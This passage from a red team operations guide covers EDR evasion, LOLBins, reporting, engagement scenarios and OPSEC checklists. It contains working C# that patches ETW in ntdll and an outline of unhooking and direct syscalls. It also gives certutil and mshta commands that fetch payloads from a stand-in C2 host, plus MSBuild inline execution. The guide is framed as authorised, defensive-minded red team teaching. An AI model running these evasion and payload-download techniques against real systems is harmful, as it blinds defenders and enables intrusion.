# offensive-advanced-redteam (continued - part 2)

Event Tracing for Windows feeds telemetry to EDR sensors. Patching ETW prevents your
activity from being logged through this channel.

```csharp
// Patch EtwEventWrite in ntdll.dll to neutralize ETW logging
// Find the function address and overwrite with a RET (xC3)
IntPtr ntdll = GetModuleHandle("ntdll.dll");
IntPtr etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
// Change memory protection, write 0xC3 (ret), restore protection
VirtualProtect(etwAddr, 1, 0x40, out uint oldProtect);
Marshal.WriteByte(etwAddr, 0xC3);
VirtualProtect(etwAddr, 1, oldProtect, out _);
```

### Unhooking and Direct Syscalls

EDR products hook ntdll.dll functions to monitor API calls. Bypass these hooks by
loading a clean copy of ntdll.dll or using direct syscalls.

```csharp
// Unhooking: read a clean copy of ntdll.dll from disk and overwrite
// the .text section of the loaded ntdll in memory
byte[] cleanNtdll = File.ReadAllBytes(@"C:\Windows\System32\ntdll.dll");
// Parse PE headers, find .text section, overwrite hooked .text with clean copy
// This removes all EDR inline hooks from ntdll functions

// Direct syscalls: call the kernel directly, bypassing ntdll entirely
// Use tools like SysWhispers3 or HellsGate to resolve syscall numbers at runtime
// Example: NtAllocateVirtualMemory via direct syscall instead of VirtualAllocEx
```

The SysWhispers approach generates assembly stubs that invoke syscalls directly,
completely bypassing any userland hooks. HellsGate and HalosGate resolve syscall
numbers dynamically by reading ntdll.dll's export table at runtime.

### LOLBins and Living Off the Land

Prefer built-in Windows binaries over custom tools. Defenders expect to see these
binaries running and may not alert on them unless the command line arguments are
suspicious.

| LOLBin | Use Case | ATT&CK Technique |
|--------|----------|------------------|
| `certutil.exe` | File download, base64 decode | T1105, T1140 |
| `mshta.exe` | Execute HTA payloads | T1218.005 |
| `rundll32.exe` | Load DLLs, execute exports | T1218.011 |
| `regsvr32.exe` | Execute scriptlets via COM | T1218.010 |
| `wmic.exe` | Process creation, lateral movement | T1047 |
| `bitsadmin.exe` | File download via BITS | T1197 |
| `curl.exe` | File download (Windows 10+) | T1105 |
| `msbuild.exe` | Execute inline C# tasks | T1127.001 |

```powershell
# Download a file using certutil (common LOLBin technique)
certutil -urlcache -split -f https://c2.example.com/payload.bin C:\Windows\Temp\payload.bin

# Execute an HTA payload via mshta
mshta https://c2.example.com/payload.hta

# Use MSBuild to execute inline C# (bypasses application whitelisting)
# Requires a .csproj or .xml file with inline Task containing your code
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.xml
```

---

## Reporting

The report is the primary deliverable of a red team engagement. It must communicate
findings to both executive leadership and technical defenders.

### Report Structure

Organize the report into distinct sections for different audiences:

1. **Executive summary** (1-2 pages): business impact in non-technical language. What could an attacker achieve? What is the risk to the organization?
2. **Engagement overview**: scope, objectives, timeline, methodology, and any limitations encountered.
3. **Attack narrative**: a chronological walkthrough of the attack chain from initial access through objective completion, with timestamps and screenshots.
4. **Technical findings**: each finding documented with description, affected systems, MITRE ATT&CK mapping, evidence (screenshots, logs), risk rating, and remediation recommendation.
5. **MITRE ATT&CK heat map**: a visual mapping of all techniques used during the engagement, highlighting where detection succeeded and where it failed.
6. **Remediation roadmap**: prioritized list of recommendations, grouped by effort and impact.
7. **Indicator appendix**: complete list of all IOCs introduced during the engagement (IPs, domains, file hashes, user accounts, registry keys).

### Purple Team Debrief

The debrief is where the engagement delivers maximum value. Conduct it within one week
of report delivery while details are fresh.

- Walk through the attack chain step by step with both the red team and blue team present.
- At each step, ask: did the blue team detect this? If yes, how quickly? If no, why not?
- Identify specific detection gaps and map them to logging, alerting, or tooling deficiencies.
- Collaboratively develop detection rules for techniques that evaded monitoring.
- Replay specific techniques in a controlled setting so defenders can tune their tools.

---

## Engagement Scenarios

### Assumed Breach

You start with an initial foothold (a workstation with standard user credentials) and
focus on post-exploitation: lateral movement, privilege escalation, and objective
completion. This tests internal detection and response without spending time on
initial access. Map primarily to TA0008 (Lateral Movement), TA0004 (Privilege
Escalation), and TA0006 (Credential Access).

### External to Internal

Full attack chain from the internet. Includes OSINT, phishing or external exploitation,
initial access, and the complete post-exploitation sequence. Tests the full kill chain
from TA0043 (Reconnaissance) through TA0010 (Exfiltration).

### Insider Threat

Simulate a malicious employee with legitimate credentials and physical access. Focus on
what damage an insider can do: accessing data beyond their role, exfiltrating
intellectual property, or sabotaging systems. Tests data loss prevention, access
controls, and behavioral analytics.

### Physical and Cyber Hybrid

Combine physical intrusion (tailgating, badge cloning, lock picking) with cyber
operations. Plant a network implant (drop box) during physical access and use it as
your initial foothold. Tests physical security controls alongside cyber defenses.

---

## Engagement Cheatsheet

```text
PHASE               KEY ACTIONS                                    ATT&CK TACTIC
-----------------------------------------------------------------------------------
Planning            Scope, ROE, deconfliction, legal auth          --
Infrastructure      Domain aging, VPS, redirectors, TLS            TA0042
Initial Access      Phishing, exploitation, physical               TA0001
Execution           Loader -> minimal implant -> full C2           TA0002
Persistence         Registry, scheduled tasks, DLL hijack          TA0003
Priv Escalation     Token manipulation, UAC bypass, kerberoast     TA0004
Defense Evasion     AMSI bypass, ETW patch, unhook, LOLBins        TA0005
Credential Access   LSASS dump, kerberoast, DCSync                 TA0006
Discovery           AD enumeration, network scanning               TA0007
Lateral Movement    WinRM, SMB, DCOM, RDP hijack                   TA0008
Collection          Stage sensitive data, encrypt                  TA0009
Exfiltration        DNS tunnel, HTTPS chunked, cloud storage       TA0010
C2                  Malleable profiles, sleep/jitter, fallbacks    TA0011
Cleanup             Remove artifacts, verify, document             --
Reporting           Narrative, findings, ATT&CK map, debrief       --
```

```text
OPSEC RULES (NON-NEGOTIABLE)
  - Team server binds to 127.0.0.1 only; all external access via redirector/tunnel
  - Kill dates on every beacon; no exceptions
  - Zero-sleep only during active hands-on-keyboard; 60s+ otherwise
  - Encrypt all collected data immediately; never store plaintext credentials
  - Separate infrastructure per tier; burning T1 must not expose T3
  - Strip metadata from all delivered files
  - Log every action with timestamp, target, technique, and deconfliction code
  - Never reuse infrastructure, domains, or tooling across engagements

INFRASTRUCTURE QUICK REFERENCE
  Redirector:   nginx/apache with URI + User-Agent filtering
  Tunnel:       cloudflared, SSH, or WireGuard to team server localhost
  Domain age:   minimum 14 days; 30 preferred; categorize within first week
  TLS:          Let's Encrypt or commercial CA; never self-signed
  DNS:          separate registrar from hosting; enable WHOIS privacy

C2 PROFILE CHECKLIST
  [ ] host_stage = false (disable staging)
  [ ] sleep/jitter configured per beacon tier
  [ ] User-Agent matches target's legitimate traffic
  [ ] URIs mimic real application endpoints
  [ ] Memory obfuscation enabled (sleep_mask, obfuscate)
  [ ] Valid TLS certificate in keystore
  [ ] Spawn-to process set to legitimate binary (not rundll32)
  [ ] Named pipes randomized (not default CS pattern)
```

---

## Key References

- MITRE ATT&CK Enterprise Matrix: https://attack.mitre.org/matrices/enterprise/
- MITRE ATT&CK Navigator: https://mitre-attack.github.io/attack-navigator/
- Red Team Operations with Cobalt Strike (Raphael Mudge): https://www.cobaltstrike.com/training
- SpecterOps Red Team Operations courses: https://specterops.io/training
- CISA Red Team Sharing Guide: https://www.cisa.gov/resources-tools/resources/cisa-red-team-sharing-guide
- TIBER-EU Framework (threat-intelligence-based ethical red teaming): https://www.ecb.europa.eu/paym/cyber-resilience/tiber-eu/html/index.en.html
- PTES (Penetration Testing Execution Standard): http://www.pentest-standard.org/
- LOLBAS Project (Living Off The Land Binaries): https://lolbas-project.github.io/
- SysWhispers3: https://github.com/klezVirus/SysWhispers3
- HellsGate / HalosGate: https://github.com/am0nsec/HellsGate
